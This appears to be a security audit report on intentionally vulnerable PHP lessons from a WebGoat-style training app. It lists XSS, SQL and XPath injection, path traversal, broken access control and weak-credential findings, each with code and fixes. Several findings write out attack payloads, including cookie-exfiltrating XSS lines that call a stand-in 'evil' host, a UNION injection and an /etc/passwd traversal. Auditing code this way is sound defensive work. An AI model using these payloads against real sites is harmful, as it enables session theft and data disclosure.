
## challenges/single/AccessControlMatrix/index.php

### [MEDIUM] Reflected XSS via unsanitized POST parameters
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are interpolated directly into the HTML response with no `htmlspecialchars()`/encoding. An attacker can submit a payload such as `user=<script>alert(document.cookie)</script>&resource=x` (or `"><img src=x onerror=...>`) and the script is reflected into the page and executed in the victim's browser, enabling session/cookie theft and arbitrary actions on behalf of the logged-in user. The `$userRoleTitle` value is also attacker-influenced indirectly (it is derived from the submitted user name lookup) and is likewise unescaped.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing authorization check on "Delete" action allows any authenticated user to delete arbitrary accounts
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-862
- **Evidence**:
```php
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The only server-side check performed is that the target is not the requester. The role of the logged-in user is fetched but never used to authorize the deletion — the `Delete` button is only hidden in the UI for non-admins. Any authenticated user (e.g. `employee`/`larry`) can POST `action=Delete&user=<admin id>` and delete any other user record, including the admin account, causing denial of service / privilege escalation by removing the administrator. The authorization decision must be enforced server-side (e.g. require `role == "admin"`).

### [HIGH] Insecure direct object reference in "View" exposes other users' sensitive data (salary, credit card)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87`
- **CWE**: CWE-639
- **Evidence**:
```php
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
```php
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
    ...
    <td>$userDetails[salary]</td>
    ...
    <td>$userDetails[cc_no]</td>
    <td>$userDetails[cc_limit]</td>
```
- **Explanation**: `showScreen3()` fetches the record for the attacker-supplied `$_POST['user']` identifier with no check that it matches the session user or that the session user is permitted to view it. An employee (whose UI only lists their own record) can submit `action=View&user=1` and read another user's salary, credit-card number and card limit. This is a horizontal/vertical privilege escalation exposing PII and financial data.

### [MEDIUM] User records rendered into HTML without output encoding (stored/reflected XSS)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:207`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='row'>
    <div class='col-md-6 col-md-offset-1'>
        <table class='table table-striped'>
            <tr>
                <th>First Name</th>
                <td>$userDetails[first_name]</td>
            </tr>
            ...
            <td>$userDetails[cc_no]</td>
```
- **Explanation**: Database values are interpolated directly into the HTML response with no `htmlspecialchars()`/escaping. Any value containing markup (e.g. a first name like `<img src=x onerror=alert(document.cookie)>`) is executed in the victim's browser when the record is displayed, allowing session-cookie theft and arbitrary actions in the WebGoat session. The same unescaped interpolation is used for the `<option>` lists at lines 129, 169 and 181.

### [MEDIUM] User passwords stored and compared in plaintext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-256
- **Evidence**:
```php
private function validateLogin($user, $pass)
{
    $userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
    return (count($userResult) > 0 ? 1: 0);
}
```
- **Explanation**: Passwords are stored in cleartext in the `password` column (see the `reset()` INSERT statements with values `larry`, `curly`, `john`, etc.) and compared directly. Any read access to the database (SQL injection elsewhere, backup file, DB dump) immediately discloses every user's credentials, and the weak, guessable passwords make credential stuffing trivial. Passwords should be stored with a salted adaptive hash (e.g. bcrypt/Argon2) and verified with `password_verify()`.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication bypass via missing password parameter
- **File**: `challenges/single/FailOpenAuthentication/index.php:79-91`
- **CWE**: CWE-287 (Improper Authentication) / CWE-390 (Detection of Error Condition Without Action)
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_NAME, $_POST['username']);

try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session is populated with the attacker-supplied `username` *before* credentials are validated, and the failure path that would delete it is skipped whenever an exception is thrown. Submitting the form with `username=webgoat` and **no `password` field at all** makes `$_POST['password']` undefined, raising a PHP error/exception that is swallowed by the `catch` block. The session data survives, so `getSessionData(self::SESSION_NAME)` returns `webgoat` and the user is treated as authenticated (lesson marked completed) without ever supplying a valid password. The same fail-open behaviour occurs for any malformed input that triggers an error inside the `try` block. Authentication must fail closed: the session must only be set after successful validation, and errors must result in denial.

### [MEDIUM] Reflected XSS via unsanitized username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:99-122`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```php
if ($user = $this->getSessionData(self::SESSION_NAME)) {
    // If user is logged in show welcome message
    $this->showWelcomeMessage($user);
}
...
private function showWelcomeMessage($username)
{
    $this->removeHTMLForm();
    $this->htmlContent .= "<h4>Welcome $username.</h4><br>
    <form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
}
```
- **Explanation**: The raw `username` value from `$_POST` is stored in the session and later interpolated directly into the HTML output with no escaping (`htmlspecialchars`). An attacker can submit `username=<script>alert(document.cookie)</script>`; because the fail-open path above also grants a "logged in" state, the payload is echoed back into the page and executed in the victim's browser, enabling session/cookie theft or arbitrary actions in the user's context. Output must be HTML-encoded before being written into the page.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Broken Access Control — administrative configuration page reachable without authorization
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-284 (Improper Access Control) / CWE-862 (Missing Authorization)
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The privileged "configuration page" (which per the lesson text allows resetting the admin password) is served purely based on the attacker-supplied `__r` request parameter matching `/conf$`. There is no session/role check, no authentication check, and no server-side authorization gate before `showConfig()` renders the admin functionality. Any unauthenticated or low-privilege user can simply request the URL ending in `/conf` (e.g. `?__r=/conf`) and gain access to the administrative configuration page, which is the classic forced-browsing flaw. The lesson is intentionally vulnerable for training purposes, but as shipped the code contains a genuine missing-authorization weakness that exposes admin-only functionality to any requester.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Reflected XSS via unescaped POST parameter
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: `$_POST['username']` is interpolated directly into the HTML response with no `htmlspecialchars()`/encoding. An attacker can submit `username=<script>document.location='http://evil/?c='+document.cookie</script>` (with `color=green` and `submit` set) and the payload is reflected into the page, executing in the victim's browser. This allows session/cookie theft and arbitrary actions performed as the victim.

### [MEDIUM] Hardcoded credentials embedded in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The account username and plaintext password are stored as class constants in a source file that is typically deployed under the web root (and often committed to version control). Anyone with read access to the source, a directory-listing/disclosure bug, or a leaked repository obtains the admin password directly, bypassing the intended authentication flow.

### [LOW] Authentication bypass via guessable knowledge-based factor with no lockout
- **File**: `challenges/single/ForgotPassword/index.php:73`
- **CWE**: CWE-307
- **Evidence**:
```php
if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
```
- **Explanation**: The "password reset" verification relies on a username plus a favorite color — a tiny, guessable value space — and the code explicitly has no lockout or rate limiting (per the lesson's own hints). An attacker can enumerate the small set of colors and usernames to satisfy the check and have the real password disclosed in the response, giving full account takeover.

## challenges/single/HTTPOnly/index.php

### [LOW] Session-like cookie set without HttpOnly and Secure flags
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag) / CWE-614 (Sensitive Cookie Without 'Secure' Attribute)
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
and
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, true);
```
- **Explanation**: The cookie `unique2u` carries a session-style identifier (`SESSION-123456678`) and is explicitly created with the `httponly` parameter set to `false` (and no `secure` flag, no `path`/`domain` restriction). Any XSS elsewhere in the application can read `document.cookie` and exfiltrate this value, and the cookie will also be transmitted over plain HTTP, enabling interception on the wire. Note that this is the deliberate teaching point of the "HTTPOnly Test" lesson (the lesson demonstrates the difference between a non-HttpOnly and an HttpOnly cookie), so the practical impact is limited to the training environment; in production code the same pattern would be a genuine session-hijacking weakness.

## challenges/single/HiddenFields/index.php

### [MEDIUM] Client-side supplied price trusted for server-side purchase total (parameter tampering)
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-602 (Client-Side Enforcement of Server-Side Security)
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The purchase total and the completion check are derived entirely from attacker-controlled POST parameters (`price`, `quantity`) that are only "hidden" in the HTML form. There is no server-side lookup of the real product price, so any client can submit `price=1&quantity=100000` and have the server compute and display an arbitrary charged amount, or submit a negative/zero price to obtain the item for free. The `price < 3000` gate is likewise evaluated on the tampered value, so the lesson's success condition is trivially bypassed. In a real application this is a classic price-manipulation/business-logic flaw (CWE-602/CWE-840) allowing direct financial loss; the fix is to resolve the price from a server-side product catalog using only the product ID supplied by the client.

## challenges/single/LogSpoofing/index.php

### [MEDIUM] Reflected XSS via unescaped username output
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The attacker-controlled `username` parameter is decoded and appended directly into the HTML response with no output encoding (`htmlspecialchars`). Submitting a payload such as `<script>alert(document.cookie)</script>` (or an `<img onerror=...>` tag) results in the script being rendered and executed in the victim's browser in the context of the WebGoat origin, allowing session/cookie theft or arbitrary actions performed as the victim. The `str_replace("\n", "<br>")` branch additionally injects raw HTML markup, confirming the value is treated as trusted HTML. The lesson's intended "log spoofing" flaw (CR/LF injection into log entries) is also present, but the direct HTML injection is an independently exploitable XSS.

## challenges/single/NumericSQLInjection/index.php

### [CRITICAL] SQL Injection via unsanitized station parameter concatenated into query
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$_POST['station']` (line 106) is passed straight into `getWeatherInfo()` and concatenated into the SQL statement with no type check, casting, or parameterization. An attacker can submit `101 OR 1=1` to dump all rows, or use UNION-based injection (e.g. `0 UNION SELECT user,password,3,4,5 FROM some_table`) to extract arbitrary data from the database, and boolean/time-based blind techniques (`AND SLEEP(5)`) to infer values. The lesson's own hints confirm the concatenation is the intended flaw.

### [HIGH] Reflected XSS through unescaped `$_POST['station']` echoed into HTML
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw POST value is interpolated into the response HTML with no `htmlspecialchars()`/encoding. Submitting `station=<script>document.location='http://evil/?c='+document.cookie</script>` causes the payload to be reflected and executed in the victim's browser, enabling session/cookie theft, CSRF token theft, or phishing within the application's origin. The same unescaped output pattern also applies to the DB-derived values rendered at lines 111-115 and 69 (stored/second-order XSS if the table contents are attacker-influenced).

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal leading to arbitrary file read
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly onto the allowed directory with no validation, normalization, or restriction of `../` sequences. An attacker can POST `file=../../../../etc/passwd` (or `....//` variants, or an absolute path trick) to escape `__DIR__/files/` and read any file readable by the web server process, e.g. `/etc/passwd`, application source code, configuration files containing database credentials, or `../../../../etc/shadow` if permissions allow. The file contents are echoed back into the response, giving full disclosure. The lesson even treats success as "completed" merely when a `/` appears in the name, confirming the traversal is the intended flaw.

### [MEDIUM] Reflected Cross-Site Scripting (XSS)
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: `$fileName` comes straight from `$_POST['file']` and is written into the HTML response without any output encoding (no `htmlspecialchars`). An attacker can submit a payload such as `file=<script>document.location='http://evil/?c='+document.cookie</script>` — the `file_exists()` check passes only if such a file exists, but the payload can be crafted as `file=<script>...</script>/` (a path with a trailing slash) or combined with a traversal path that resolves to an existing directory/file, so the injected markup is reflected and executed in the victim's browser, enabling session hijacking or CSRF against the authenticated user.

## challenges/single/SessionFixation/index.php

### [HIGH] Reflected XSS via unescaped email content output
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
    private function showStage2($emailContent)
    {
        $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
        $this->htmlContent .= $emailContent;
    }
```
- **Explanation**: `$emailContent` originates directly from `$_POST['content']` (line 79) and is appended to the page output without any HTML encoding. An attacker submits a stage-1 payload such as `<script>document.location='//evil/?c='+document.cookie</script>`; it is stored in the session and rendered verbatim in stage 2, executing attacker JavaScript in the victim's browser. This allows session/cookie theft and arbitrary actions performed as the victim.

### [MEDIUM] Host header injection / reflected XSS in generated link
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-644 / CWE-79
- **Evidence**:
```php
        $anchor = "<a href='?'";
        $anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
```
- **Explanation**: `$_SERVER['HTTP_HOST']` is attacker-controlled (sent by the client in the Host header) and is interpolated into an HTML attribute without validation or escaping. A request with `Host: '><script>alert(1)</script>` injects markup into the rendered page, producing reflected XSS. The same value is also used to build the link the user is expected to click, so a spoofed host can redirect the victim to an attacker-controlled domain.

### [LOW] Hardcoded authentication credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "Jane";
    const PASSWORD = "tarzan";
```
- **Explanation**: Credentials are embedded in source code and compared with plain `==` (line 89), so anyone with repository access (or the deployed source) can authenticate. Passwords should be stored as salted hashes in a configuration/secret store, not as plaintext constants.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Predictable, weakly-encoded authentication cookie (no cryptographic integrity)
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```php
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
...
if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
    // If the cookie is correctly guessed
    $this->showWelcomeMessage(self::USERNAME3);
    $this->setCompleted(true);
}
...
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }
    return strrev($string);
}
```
- **Explanation**: The session/authentication token is a trivially reversible transformation (each byte incremented by 1, then reversed) of `username + "12345"`. There is no server-side secret, no HMAC/signature, and no random nonce, so any attacker who knows or guesses a valid username can compute a valid cookie offline and impersonate that user. The hardcoded salt `SALT = "12345"` (line 35) is public in the source, and the third account `alice` is never issued by the login form yet is accepted when its cookie is forged, so the cookie value is fully attacker-computable. The cookie is also compared with `==` and carries no `HttpOnly`/`Secure`/`SameSite` flags (line 72, 75, 84), so it can be read or injected by script or over plaintext HTTP. Impact: full account impersonation / authentication bypass.

### [MEDIUM] Hardcoded cryptographic salt and credentials in source
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```php
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: The salt used to derive the authentication cookie is a hardcoded constant embedded in the source tree, and the accepted usernames/passwords are hardcoded (password == username). Because the salt provides no secrecy, the derived cookie values are deterministic and enumerable, allowing an attacker to forge a valid `AuthCookie` for any known account without any prior credential.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in authentication query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `username` and `pass` values are interpolated directly into the XPath expression with no escaping or parameterization. An attacker can break out of the string literal and inject arbitrary XPath predicates, e.g. `username='x' or '1'='1` or `passwd='x' or 1=1] | //employee[`, causing the query to return all employee nodes. This bypasses the login check (the code treats `count($employees) > 1` as success) and discloses every employee's `loginID`, `accountno` and `salary` from the XML store. The same technique can be used to extract data outside the intended node set. Fix: use `xpath()` with a bound variable query (`$xml->xpath($query, $variables)`) or escape quotes via `addslashes()`/proper XPath literal escaping.

## challenges/single/XSS1/index.php

### [MEDIUM] Reflected XSS via unsanitized `pin` parameter
- **File**: `challenges/single/XSS1/index.php:71`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
}
```
- **Explanation**: `$_POST['pin']` is interpolated directly into the HTML response with no output encoding (no `htmlspecialchars()`). The `is_numeric()`/`strlen()` check only controls *whether* the value is echoed — it does not sanitize it, and a non-numeric payload such as `<script>alert(document.cookie)</script>` fails `is_numeric()` and is therefore reflected verbatim. An attacker can craft a form/link that POSTs a malicious `pin` value, causing arbitrary JavaScript to execute in the victim's browser within the application's origin (session/JSESSIONID theft, CSRF-token exfiltration, DOM manipulation). This is the intentionally vulnerable lesson code, but as shipped it is a genuine reflected XSS sink.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->addMessage($_POST['message']);
...
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: The user-supplied `$_POST['message']` is stored in the database (parameterized insert, so no SQLi) but is later concatenated directly into the HTML response with no output encoding or sanitization. An attacker submits a payload such as `<script>document.location='http://evil/?c='+document.cookie</script>`; it is persisted and rendered verbatim for every user who loads the lesson page, executing in their browser context. This allows session/cookie theft, CSRF-token exfiltration, and account takeover of any user (including admins) viewing the page. Fix: apply `htmlspecialchars($message, ENT_QUOTES, 'UTF-8')` (or a templating engine with auto-escaping) before output.

## challenges/single/XSS3/index.php

_No vulnerabilities found._
